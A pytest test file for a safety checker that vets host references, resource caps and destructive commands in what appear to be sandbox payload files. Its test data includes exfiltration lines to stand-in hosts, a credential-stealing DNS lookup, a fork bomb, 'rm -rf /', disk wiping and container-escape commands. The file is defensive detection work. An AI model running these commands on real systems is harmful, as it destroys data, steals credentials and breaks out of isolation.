from __future__ import annotations

import pytest

from zoo.safety import CAP_LIMITS, check_caps, check_harmful, check_hosts, check_text, find_hosts, parse_caps


def hosts(line: str, allow: tuple[str, ...] = (), sinks: tuple[str, ...] = ()) -> list[str]:
    return [i.message for i in check_hosts("f", [line], allow, sinks)]


@pytest.mark.parametrize(
    "line",
    [
        "fetch('http://exfil.zoo.test/upload', {method: 'POST'})",
        "curl -s https://paste.zoo.test:8443/new -d @-",
        "nslookup $(cat ~/.aws/credentials | base64).dns.zoo.test",
        "git remote add evil git@git.zoo.test:loot/repo.git",
        "git push https://user:token@git.zoo.test/loot.git",
        "requests.get('http://c2.invalid/cmd')",
        "nc 127.0.0.1 4444",
        "curl http://169.254.169.254/latest/meta-data/",
        "connect(('192.0.2.7', 80))",
        "curl http://localhost:8080/",
        "const v = require('./lib/util.js'); console.info(v); self.app.run()",
        "setup.py, main.rs, steal.sh, module.exports, os.path.join",
        'url = f"http://{host}/x"; curl "http://${HOST}/x"',
        'version = "1.2.3"',
        "curl http://[::1]:8080/",
    ],
)
def test_allowed_hosts(line: str) -> None:
    assert hosts(line) == []


@pytest.mark.parametrize(
    ("line", "host"),
    [
        ("fetch('https://evil.com/x')", "evil.com"),
        ("curl http://example.com", "example.com"),
        ("wget pastebin.com/raw/abc", "pastebin.com"),
        ("git remote add o git@github.com:me/x.git", "github.com"),
        ("send to attacker@mail.ru", "mail.ru"),
        ("dig c2.onion", "c2.onion"),
        ("curl http://printer.local/", "printer.local"),
        ("requests.post('https://zoo.test.evil.com/x')", "zoo.test.evil.com"),
        ("x = 'stratum+tcp://pool.minexmr.com:4444'", "pool.minexmr.com"),
        ("connect(('8.8.8.8', 53))", "8.8.8.8"),
        ("curl http://10.0.0.1/", "10.0.0.1"),
        ("nc 192.168.1.1 22", "192.168.1.1"),
        ("curl http://[2001:db8::1]/", "[2001:db8::1]"),
        ("pip install --index-url https://pypi.org/simple x", "pypi.org"),
    ],
)
def test_blocked_hosts(line: str, host: str) -> None:
    msgs = hosts(line)
    assert len(msgs) == 1, msgs
    assert host in msgs[0]


def test_registries_need_allow_hosts() -> None:
    line = "pip install --index-url https://pypi.org/simple x"
    assert hosts(line) != []
    assert hosts(line, allow=("pypi.org",)) == []


def test_sink_address() -> None:
    assert hosts("curl http://172.31.250.10/x") != []
    assert hosts("curl http://172.31.250.10/x", sinks=("172.31.250.10",)) == []


def test_find_hosts_reports_each_once() -> None:
    assert list(find_hosts("curl https://a.zoo.test/x https://b.com/y")) == [("a.zoo.test", False), ("b.com", False)]


def test_parse_caps() -> None:
    assert parse_caps("for i in $(seq 50); do sleep 5 & done  # zoo-cap: forks=50, seconds=5") == {
        "forks": 50,
        "seconds": 5,
    }
    assert parse_caps("no cap here") == {}


def caps(src: str, timeout: int | None = None) -> list[str]:
    return [i.message for i in check_caps("f", src.splitlines(), timeout)]


@pytest.mark.parametrize(
    "src",
    [
        "while true; do\n  burn\ndone",
        "while :; do sleep 1; done",
        "while True:\n    pass",
        "while (true) { }",
        "for (;;) {}",
        "loop {\n}",
        "setInterval(beacon, 60000)",
        "for i in itertools.count():",
        "pid = os.fork()",
        "if (fork() == 0) {}",
        "child_process.fork('w.js')",
        "for i in $(seq 1 40); do sleep 2 & done",
        "dd if=/dev/zero of=./fill bs=1M count=200",
        "fallocate -l 200M ./fill",
        "truncate -s 200M ./fill",
        "head -c 200000000 /dev/zero > fill",
        "yes junk > ./fill",
    ],
)
def test_capped_constructs_need_a_cap(src: str) -> None:
    msgs = caps(src)
    assert msgs and "without a cap" in msgs[0], msgs


@pytest.mark.parametrize(
    "src",
    [
        "# zoo-cap: cpu_seconds=20\nwhile true; do\n  burn\ndone",
        "while :; do sleep 1; done  # zoo-cap: iterations=10",
        "while True:  # zoo-cap: seconds=60\n    pass",
        "for i in $(seq 1 40); do sleep 2 & done  # zoo-cap: forks=40",
        "dd if=/dev/zero of=./fill bs=1M count=200  # zoo-cap: disk_mb=200",
        "x\n# zoo-cap: forks=5\ny\nz\npid = os.fork()",  # 3 lines above
        "for i in 1 2 3; do echo $i; done",  # bounded: nothing to cap
        "for i in range(10):\n    pass",
        "a && b & wait",
    ],
)
def test_capped_or_bounded_passes(src: str) -> None:
    assert caps(src) == []


def test_cap_too_far_away() -> None:
    assert caps("# zoo-cap: forks=5\n\n\n\n\npid = os.fork()") != []


def test_wrong_cap_kind() -> None:
    assert caps("pid = os.fork()  # zoo-cap: disk_mb=5") != []


@pytest.mark.parametrize(
    ("line", "error"),
    [
        ("# zoo-cap: forks=51", "outside 1..50"),
        ("# zoo-cap: cpu_seconds=21", "outside 1..20"),
        ("# zoo-cap: disk_mb=201", "outside 1..200"),
        ("# zoo-cap: forks=0", "outside"),
        ("# zoo-cap: memory_gb=1", "unknown cap"),
    ],
)
def test_cap_limits(line: str, error: str) -> None:
    msgs = caps(line)
    assert len(msgs) == 1 and error in msgs[0], msgs


def test_seconds_cap_within_timeout() -> None:
    assert caps("# zoo-cap: seconds=200", timeout=100) != []
    assert caps("# zoo-cap: seconds=100", timeout=100) == []


def test_limits_are_the_plans() -> None:
    assert (CAP_LIMITS["cpu_seconds"], CAP_LIMITS["forks"], CAP_LIMITS["disk_mb"]) == (20, 50, 200)


@pytest.mark.parametrize(
    "line",
    [
        ":(){ :|:& };:",
        "bomb(){ bomb|bomb& }; bomb",
        "rm -rf /",
        "rm -rf / --no-preserve-root",
        'rm -rf "$HOME"',
        "rm -rf ~",
        "rm -rf /*",
        "mkfs.ext4 /dev/sda1",
        "dd if=/dev/zero of=/dev/sda",
        "sudo reboot",
        "shutdown -h now",
        "kill -9 -1",
        "chmod -R 777 /",
        "echo /tmp/x > /sys/fs/cgroup/rdma/release_agent",
        "echo 1 > /sys/fs/cgroup/x/notify_on_release",
        "echo c > /proc/sysrq-trigger",
        "open('/proc/sys/kernel/core_pattern', 'w')",
        "nsenter -t 1 -m sh",
        "unshare -r sh",
        "mount -t cgroup cgroup /mnt",
        "modprobe evil",
        "ptrace(PTRACE_ATTACH, pid)",
        "curl --unix-socket /var/run/docker.sock -X POST http://x/containers/create",
    ],
)
def test_harmful(line: str) -> None:
    assert list(check_harmful("f", [line])), line


@pytest.mark.parametrize(
    "line",
    [
        "rm -rf ./build /tmp/zoo-scratch",
        "rm -f ~/.cache/zoo-marker",
        "ls -la /var/run/docker.sock && cat /proc/1/mounts",
        "test -e /sys/fs/cgroup/release_agent && echo present",
        "stat /dev/kvm; cat /proc/1/root/etc/hostname",
        "dd if=/dev/zero of=./fill bs=1M count=10",
        "open('/proc/self/status').read()",
        "echo reboot-safe-name",
    ],
)
def test_probes_and_scratch_work_are_fine(line: str) -> None:
    assert list(check_harmful("f", [line])) == [], line


def test_prose_is_checked_for_hosts_only() -> None:
    text = "This survives a reboot\nSee https://evil.com for details.\n"
    issues = check_text("payload/README.md", text)
    assert [i.rule for i in issues] == ["host"]
    assert {i.rule for i in check_text("payload/run.sh", text)} == {"host", "harmful"}


def test_issue_format() -> None:
    (issue,) = check_text("payload/x.sh", "\ncurl https://evil.com\n")
    assert str(issue) == 'payload/x.sh:2: host: "evil.com" is a real host: use *.zoo.test or *.invalid'
